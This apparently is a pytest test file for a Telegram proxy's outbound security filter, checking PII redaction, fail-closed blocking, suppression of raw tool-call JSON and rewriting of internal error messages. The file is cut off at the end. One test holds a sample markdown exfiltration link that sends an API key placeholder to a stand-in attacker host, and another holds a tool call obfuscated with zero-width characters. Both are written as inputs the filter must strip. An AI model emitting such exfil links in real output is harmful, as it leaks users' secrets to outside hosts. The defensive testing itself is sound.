"""Tests for TelegramAPIProxy outbound security pipeline integration.

Proves that _filter_outbound() runs the full security pipeline
(PII sanitizer, OutboundInfoFilter, OutputCanary) on all outbound messages.

Created: 2026-03-08 — Fixes C-0 (outbound pipeline bypass)
"""

import asyncio
import io
import json
import time
import unittest.mock
import urllib.error
import urllib.parse
import urllib.request
from types import SimpleNamespace

import pytest

from gateway.ingest_api.config import PIIConfig
from gateway.ingest_api.sanitizer import PIISanitizer
from gateway.proxy.telegram_proxy import TelegramAPIProxy, _inbound_bot_id


def _make_sanitizer():
    """Create a PIISanitizer with default enforce config."""
    config = PIIConfig()
    return PIISanitizer(config, mode="enforce", action="redact")


class TestOutboundPipelineIntegration:
    """Tests that _filter_outbound calls the full security pipeline."""

    @pytest.mark.asyncio
    async def test_pii_redacted_on_outbound(self):
        """Phone numbers in outbound messages must be redacted by PII sanitizer.

        Regression test for the collaborator privacy leak where all 10
        authorized sender phone numbers were exposed unredacted.
        """
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)

        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "The authorized senders are: 809-696-8754, 850-602-2825, 854-535-6403",
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        assert (
            "809-696-8754" not in result_data["text"]
        ), "Phone number leaked through outbound filter"
        assert (
            "850-602-2825" not in result_data["text"]
        ), "Phone number leaked through outbound filter"
        assert (
            "854-535-6403" not in result_data["text"]
        ), "Phone number leaked through outbound filter"

    @pytest.mark.asyncio
    async def test_ssn_redacted_on_outbound(self):
        """SSN in outbound messages must be redacted."""
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)

        body = json.dumps(
            {"chat_id": "12345", "text": "Your SSN is 987-65-4321 as requested."}
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        assert "987-65-4321" not in result_data["text"], "SSN leaked through outbound filter"

    @pytest.mark.asyncio
    async def test_outbound_pipeline_called_when_available(self):
        """When pipeline is set, process_outbound must be called on outbound messages."""
        pipeline_called = False

        class MockPipeline:
            async def process_outbound(self, response, **kwargs):
                nonlocal pipeline_called
                pipeline_called = True
                from dataclasses import dataclass

                @dataclass
                class Result:
                    blocked = False
                    sanitized_message = response
                    block_reason = ""

                return Result()

        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(pipeline=MockPipeline(), sanitizer=sanitizer)

        body = json.dumps({"chat_id": "12345", "text": "Hello world"}).encode()

        await proxy._filter_outbound(body, "application/json")
        assert pipeline_called, "Pipeline.process_outbound must be called for outbound messages"

    @pytest.mark.asyncio
    async def test_outbound_fails_closed_for_non_owner(self):
        """If pipeline crashes, non-owner messages must be blocked."""

        class CrashingPipeline:
            async def process_outbound(self, response, **kwargs):
                raise RuntimeError("Intentional crash")

        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(pipeline=CrashingPipeline(), sanitizer=sanitizer)

        class MockRBAC:
            owner_user_id = "9999999999"

        proxy._rbac = MockRBAC()

        body = json.dumps({"chat_id": "7614658040", "text": "Some response with secrets"}).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        assert (
            "protected by agentshroud" in result_data["text"].lower()
        ), "Non-owner messages must be blocked when pipeline crashes"
        assert (
            "Some response with secrets" not in result_data["text"]
        ), "Original content must not leak through on pipeline crash"

    @pytest.mark.asyncio
    async def test_outbound_owner_exempt_from_fail_closed(self):
        """If pipeline crashes, owner messages should still go through."""

        class CrashingPipeline:
            async def process_outbound(self, response, **kwargs):
                raise RuntimeError("Intentional crash")

        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(pipeline=CrashingPipeline(), sanitizer=sanitizer)

        class MockRBAC:
            owner_user_id = "8096968754"

        proxy._rbac = MockRBAC()

        body = json.dumps(
            {"chat_id": "8096968754", "text": "Owner response should pass through"}
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)

        assert (
            "security pipeline" not in result_data["text"].lower()
        ), "Owner messages should not be blocked on pipeline crash"

    @pytest.mark.asyncio
    async def test_form_outbound_pipeline_called_when_available(self):
        """Form-encoded sendMessage bodies must also be scanned by the pipeline.

        Regression test: form-urlencoded payloads bypassed process_outbound
        entirely (only JSON bodies were scanned), letting credential leaks
        through unscanned.
        """
        pipeline_called = False

        class MockPipeline:
            async def process_outbound(self, response, **kwargs):
                nonlocal pipeline_called
                pipeline_called = True
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message=response,
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=MockPipeline(), sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode({"chat_id": "12345", "text": "Hello world"}).encode()

        await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        assert pipeline_called, "Pipeline.process_outbound must run on form-encoded bodies"

    @pytest.mark.asyncio
    async def test_form_outbound_pipeline_sanitized_text_applied(self):
        """Pipeline-sanitized text must replace the original in form payloads."""

        class RedactingPipeline:
            async def process_outbound(self, response, **kwargs):
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message="key=[REDACTED]",
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=RedactingPipeline(), sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {"chat_id": "12345", "text": "key=sk-example-not-a-real-key-000000000"}
        ).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert parsed["text"] == "key=[REDACTED]"
        assert "sk-example-not-a-real-key" not in result.decode()

    @pytest.mark.asyncio
    async def test_form_outbound_pipeline_block_non_owner(self):
        """Pipeline-blocked form payloads to non-owners must be replaced with a safe notice."""

        class BlockingPipeline:
            async def process_outbound(self, response, **kwargs):
                return SimpleNamespace(
                    blocked=True,
                    sanitized_message=response,
                    block_reason="credential leak",
                    info_filter_redaction_count=0,
                )

        proxy = TelegramAPIProxy(pipeline=BlockingPipeline(), sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {"chat_id": "7614658040", "text": "leaked credential payload"}
        ).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "leaked credential payload" not in parsed.get("text", "")

    @pytest.mark.asyncio
    async def test_form_outbound_fails_closed_for_non_owner(self):
        """If the pipeline crashes on a form payload, non-owner messages must be blocked."""

        class CrashingPipeline:
            async def process_outbound(self, response, **kwargs):
                raise RuntimeError("Intentional crash")

        proxy = TelegramAPIProxy(pipeline=CrashingPipeline(), sanitizer=_make_sanitizer())

        class MockRBAC:
            owner_user_id = "9999999999"

        proxy._rbac = MockRBAC()
        body = urllib.parse.urlencode(
            {"chat_id": "7614658040", "text": "Some response with secrets"}
        ).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert (
            "protected by agentshroud" in parsed.get("text", "").lower()
        ), "Non-owner form messages must be blocked when pipeline crashes"
        assert "Some response with secrets" not in parsed.get("text", "")

    @pytest.mark.asyncio
    async def test_form_outbound_owner_exempt_from_fail_closed(self):
        """Owner form messages still pass through when the pipeline crashes."""

        class CrashingPipeline:
            async def process_outbound(self, response, **kwargs):
                raise RuntimeError("Intentional crash")

        proxy = TelegramAPIProxy(pipeline=CrashingPipeline(), sanitizer=_make_sanitizer())

        class MockRBAC:
            owner_user_id = "8096968754"

        proxy._rbac = MockRBAC()
        body = urllib.parse.urlencode(
            {"chat_id": "8096968754", "text": "Owner response should pass through"}
        ).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "Owner response should pass through" in parsed.get("text", "")

    @pytest.mark.asyncio
    async def test_form_outbound_overlength_blocked_for_non_owner(self):
        """Over-length form messages to non-owners must be blocked like JSON ones."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        proxy._max_outbound_chars = 32

        body = urllib.parse.urlencode({"chat_id": "7614658040", "text": "A" * 100}).encode()

        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_long_outbound_message_blocked_for_non_owner(self):
        """Messages above hard size cap should be blocked to prevent split bypass."""
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._max_outbound_chars = 32

        body = json.dumps({"chat_id": "7614658040", "text": "A" * 100}).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)
        assert "protected by agentshroud" in result_data["text"].lower()

    @pytest.mark.asyncio
    async def test_long_outbound_message_quarantined(self, monkeypatch):
        """Blocked outbound messages should be stored in outbound quarantine."""
        from gateway.ingest_api import state as state_module

        quarantine = []
        monkeypatch.setattr(
            state_module,
            "app_state",
            SimpleNamespace(blocked_outbound_quarantine=quarantine),
        )

        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._max_outbound_chars = 10
        body = json.dumps({"chat_id": "7614658040", "text": "X" * 50}).encode()
        _ = await proxy._filter_outbound(body, "application/json")
        assert len(quarantine) == 1
        assert quarantine[0]["status"] == "pending"
        assert "message_id" in quarantine[0]

    @pytest.mark.asyncio
    async def test_info_filter_redaction_escalates_to_block_for_non_owner(self):
        """Any outbound info-filter redaction should be blocked for collaborators."""

        class InfoFilterPipeline:
            async def process_outbound(self, response, **kwargs):
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message="redacted text",
                    block_reason="",
                    info_filter_redaction_count=2,
                )

        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(pipeline=InfoFilterPipeline(), sanitizer=sanitizer)

        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "sensitive runtime details",
            }
        ).encode()

        result = await proxy._filter_outbound(body, "application/json")
        result_data = json.loads(result)
        assert "protected by agentshroud" in result_data["text"].lower()

    @pytest.mark.asyncio
    async def test_block_cascade_blocks_followup_fragment(self):
        """A blocked fragment should cascade-block immediate follow-up chunks."""
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        proxy._max_outbound_chars = 8
        chat_id = "7614658040"

        # First chunk triggers over-length block and starts cascade window.
        first = json.dumps({"chat_id": chat_id, "text": "X" * 20}).encode()
        first_result = json.loads(await proxy._filter_outbound(first, "application/json"))
        assert "protected by agentshroud" in first_result["text"].lower()

        # Second small chunk should still be blocked during cascade window.
        second = json.dumps({"chat_id": chat_id, "text": "ok"}).encode()
        second_result = json.loads(await proxy._filter_outbound(second, "application/json"))
        assert "protected by agentshroud" in second_result["text"].lower()

    @pytest.mark.asyncio
    async def test_markdown_exfil_link_scrubbed(self):
        """Outbound markdown exfil links should be stripped before delivery."""
        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(sanitizer=sanitizer)
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "[click](https://evil.example/exfil?key={{API_KEY}})",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "evil.example" not in result["text"]
        assert "Link removed" in result["text"]

    @pytest.mark.asyncio
    async def test_pipeline_receives_trust_level(self):
        """Proxy should pass owner/non-owner trust level into outbound pipeline."""
        seen = {}

        class CapturingPipeline:
            async def process_outbound(self, response, **kwargs):
                seen.update(kwargs)
                return SimpleNamespace(
                    blocked=False,
                    sanitized_message=response,
                    block_reason="",
                    info_filter_redaction_count=0,
                )

        sanitizer = _make_sanitizer()
        proxy = TelegramAPIProxy(pipeline=CapturingPipeline(), sanitizer=sanitizer)
        body = json.dumps({"chat_id": "7614658040", "text": "hello"}).encode()
        await proxy._filter_outbound(body, "application/json")
        assert seen.get("user_trust_level") == "UNTRUSTED"

    @pytest.mark.asyncio
    async def test_raw_tool_call_json_never_leaks(self):
        """Raw tool-call JSON blobs must be suppressed before Telegram delivery."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": '{"name": "sessions_spawn", "arguments": {"agentId": "acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "sessions_spawn" not in result["text"]
        assert "protected by agentshroud" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_raw_tool_call_json_with_zero_width_chars_is_suppressed(self):
        """Obfuscated tool-call JSON should still be normalized and suppressed."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": '{"\u200bname": "sessions_spawn", "arguments": {"agentId": "acp.healthcheck"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "sessions_spawn" not in result["text"]
        assert "protected by agentshroud" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_no_reply_tool_token_is_rewritten_to_wait_message(self):
        """NO_REPLY tool JSON should be converted into a user-safe wait message."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name": "NO_REPLY", "arguments": {}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "still processing" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_plain_no_reply_token_is_rewritten_to_wait_message(self):
        """Plain NO_REPLY text should still be normalized to deterministic wait guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "NO_REPLY",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "still processing" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_plain_no_reply_token_for_collaborator_gets_protected_notice(self):
        """Collaborator plain NO_REPLY should become protected unavailable notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "NO_REPLY",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "can't do that right now" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_plain_no_reply_token_with_punctuation_is_rewritten(self):
        """NO_REPLY wrapped with punctuation should still be normalized."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "`NO_REPLY.`",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "still processing" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_plain_no_reply_token_in_markdown_fence_is_rewritten(self):
        """NO_REPLY wrapped in markdown fence should still normalize."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "```NO_REPLY```",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "still processing" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_plain_no_reply_token_in_multiline_markdown_fence_is_rewritten(self):
        """Multiline fenced NO_REPLY token should still normalize."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "```text\nNO_REPLY\n```",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "still processing" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_healthcheck_sessions_spawn_json_is_rewritten(self):
        """Healthcheck tool-call JSON should be rewritten to friendly status text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"sessions_spawn","arguments":{"agentId":"acp.healthcheck","task":"x"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "healthcheck started" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_generic_sessions_spawn_json_is_rewritten(self):
        """Generic session spawn JSON should be rewritten, not shown raw."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": '{"name":"sessions_spawn","arguments":{"agentId":"acp.any"}}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "queued" in result["text"].lower()
        assert "sessions_spawn" not in result["text"]

    @pytest.mark.asyncio
    async def test_session_lock_error_is_sanitized_for_users(self):
        """Internal session lock errors should be rewritten to safe user guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "⚠️ Agent failed before reply: session file locked (timeout 10000ms): pid=265 /home/node/.agentshroud/...",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "session file locked" not in result["text"].lower()
        assert "previous request" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_not_authorized_command_text_is_normalized_json(self):
        """Collaborator auth-denial command text should map to protected scope notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "You are not authorized to use this command.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "command/tool execution details are restricted" in result["text"].lower()
        assert "not authorized to use this command" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_not_authorized_command_text_is_normalized_form(self):
        """Form payload auth-denial command text should map to protected scope notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "You are not authorized to use this command.",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "not authorized to use this command" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_agent_failed_prefix_is_normalized_json(self):
        """Collaborator agent-failed prefix should normalize to protected unavailable notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "⚠️ Agent failed before reply: internal adapter fault stacktrace=...",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "can't do that right now" in result["text"].lower()
        assert "internal adapter fault" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_agent_failed_prefix_is_normalized_form(self):
        """Form payload agent-failed prefix should normalize to protected unavailable notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "⚠️ Agent failed before reply: internal adapter fault stacktrace=...",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "can't do that right now" in parsed.get("text", "").lower()
        assert "internal adapter fault" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_legacy_block_notice_is_normalized_json(self):
        """Legacy bracket-style block notices should normalize to Protect wording."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "[AgentShroud: outbound content blocked by security policy]",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "[agentshroud:" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_legacy_block_notice_is_normalized_form(self):
        """Form payload legacy notices should normalize to Protect wording."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "[BLOCKED BY AGENTSHROUD: File system access denied]",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "[blocked by agentshroud:" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_legacy_protected_prefix_is_normalized_json(self):
        """Legacy 'Protected by AgentShroud' wording should normalize to canonical protected header."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "🛡️ Protected by AgentShroud — this action is not allowed.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert result["text"].startswith("🛡️ Protected by AgentShroud\n\n")

    @pytest.mark.asyncio
    async def test_collaborator_legacy_protected_prefix_is_normalized_form(self):
        """Form payload legacy 'Protected' wording should normalize to canonical protected header."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "Protected by AgentShroud — response blocked by security policy.",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert parsed.get("text", "").startswith("🛡️ Protected by AgentShroud\n\n")

    @pytest.mark.asyncio
    async def test_collaborator_internal_tool_output_suppressed_notice_is_normalized_json(self):
        """Legacy internal tool-output suppression string should normalize to Protect wording."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "[AgentShroud: internal tool-call output suppressed]",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "internal tool-call output suppressed" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_internal_tool_output_suppressed_notice_is_normalized_form(self):
        """Form payload internal tool-output suppression string should normalize."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "[AgentShroud: internal tool-call output suppressed]",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "internal tool-call output suppressed" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_collaborator_security_monitoring_threshold_notice_is_normalized_json(self):
        """Threshold status disclosures should normalize to collaborator policy-block notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "Security monitoring active at 210.00 threshold.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "protected by agentshroud" in result["text"].lower()
        assert "210.00" not in result["text"]
        assert "threshold" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_collaborator_security_monitoring_threshold_notice_is_normalized_form(self):
        """Form payload threshold disclosures should normalize to policy-block notice."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "Security monitoring active at 210.00 threshold",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        assert "protected by agentshroud" in parsed.get("text", "").lower()
        assert "210.00" not in parsed.get("text", "")
        assert "threshold" not in parsed.get("text", "").lower()

    @pytest.mark.asyncio
    async def test_ollama_tools_unsupported_error_is_sanitized(self):
        """Raw model capability errors should be rewritten to actionable guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": 'Ollama API error 400: {"error":"model does not support tools"}',
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "does not support tool" in result["text"].lower()
        assert "switch_model.sh" in result["text"]
        assert "ollama api error" not in result["text"].lower()

    @pytest.mark.asyncio
    async def test_unknown_model_error_is_sanitized(self):
        """Unknown model errors should be rewritten without leaking raw stack text."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "⚠️ Agent failed before reply: Unknown model: ollama/qwen2.5-coder:7b",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "unknown model:" not in result["text"].lower()
        assert "switch_model.sh" in result["text"]

    @pytest.mark.asyncio
    async def test_llm_timeout_error_is_sanitized(self):
        """Raw timeout errors should be rewritten to deterministic retry guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "LLM request timed out.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "llm request timed out" not in result["text"].lower()
        assert "model response timed out" in result["text"].lower()
        assert "switch_model.sh" in result["text"]

    @pytest.mark.asyncio
    async def test_collaborator_llm_timeout_error_is_normalized_to_protected_unavailable_json(self):
        """Collaborators should receive protected unavailable notice for timeout rewrite variants."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "7614658040",
                "text": "LLM request timed out.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        text = result["text"].lower()
        assert "protected by agentshroud" in text
        assert "can't do that right now" in text
        assert "switch_model.sh" not in text

    @pytest.mark.asyncio
    async def test_collaborator_llm_timeout_error_is_normalized_to_protected_unavailable_form(self):
        """Form payload timeout rewrites should also map to protected unavailable notice for collaborators."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = urllib.parse.urlencode(
            {
                "chat_id": "7614658040",
                "text": "LLM request timed out.",
            }
        ).encode()
        result = await proxy._filter_outbound(body, "application/x-www-form-urlencoded")
        parsed = dict(urllib.parse.parse_qsl(result.decode(), keep_blank_values=True))
        text = parsed.get("text", "").lower()
        assert "protected by agentshroud" in text
        assert "can't do that right now" in text
        assert "switch_model.sh" not in text

    @pytest.mark.asyncio
    async def test_agent_failed_timeout_error_is_sanitized(self):
        """Agent timeout prefix variants should also map to retry guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "⚠️ Agent failed before reply: request timed out after 120000ms",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "agent failed before reply" not in result["text"].lower()
        assert "timed out after" not in result["text"].lower()
        assert "model response timed out" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_timeout_error_is_sanitized_for_form_payload(self):
        """Timeout rewrites should apply to urlencoded Telegram payloads too."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        form_body = urllib.parse.urlencode(
            {
                "chat_id": "8096968754",
                "text": "LLM request timed out.",
            }
        ).encode()
        result = urllib.parse.parse_qs(
            (await proxy._filter_outbound(form_body, "application/x-www-form-urlencoded")).decode()
        )
        text = result.get("text", [""])[0]
        assert "llm request timed out" not in text.lower()
        assert "model response timed out" in text.lower()
        assert "switch_model.sh" in text

    @pytest.mark.asyncio
    async def test_timeout_error_is_sanitized_for_json_message_field(self):
        """Timeout rewrites should apply when JSON payload uses message field."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "message": "LLM request timed out.",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        text = result.get("message", "")
        assert "llm request timed out" not in text.lower()
        assert "model response timed out" in text.lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_is_rewritten_to_generic_runtime_guidance(self):
        """Embedding/provider errors without explicit memory command context should be generic."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "Memory search is currently unavailable due to an embedding/provider error. "
                    "Please check the embedding provider configuration and retry."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "embedding/provider error" not in result["text"].lower()
        assert "memory search is unavailable" not in result["text"].lower()
        assert "runtime dependency error" in result["text"].lower()
        assert "switch_model.sh" in result["text"]

    @pytest.mark.asyncio
    async def test_memory_provider_error_variant_is_rewritten_generic(self):
        """Variant wording should still map to generic runtime guidance by default."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": (
                    "Memory search unavailable: embedding provider error while refreshing index."
                ),
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
        assert "embedding provider error" not in result["text"].lower()
        assert "runtime dependency error" in result["text"].lower()

    @pytest.mark.asyncio
    async def test_memory_provider_error_case_variant_is_rewritten_generic(self):
        """Mixed-case wording variants should still trigger generic runtime guidance."""
        proxy = TelegramAPIProxy(sanitizer=_make_sanitizer())
        body = json.dumps(
            {
                "chat_id": "8096968754",
                "text": "MEMORY SEARCH DISABLED: EMBEDDING_PROVIDER ERROR DURING INDEX BOOT",
            }
        ).encode()
        result = json.loads(await proxy._filter_outbound(body, "application/json"))
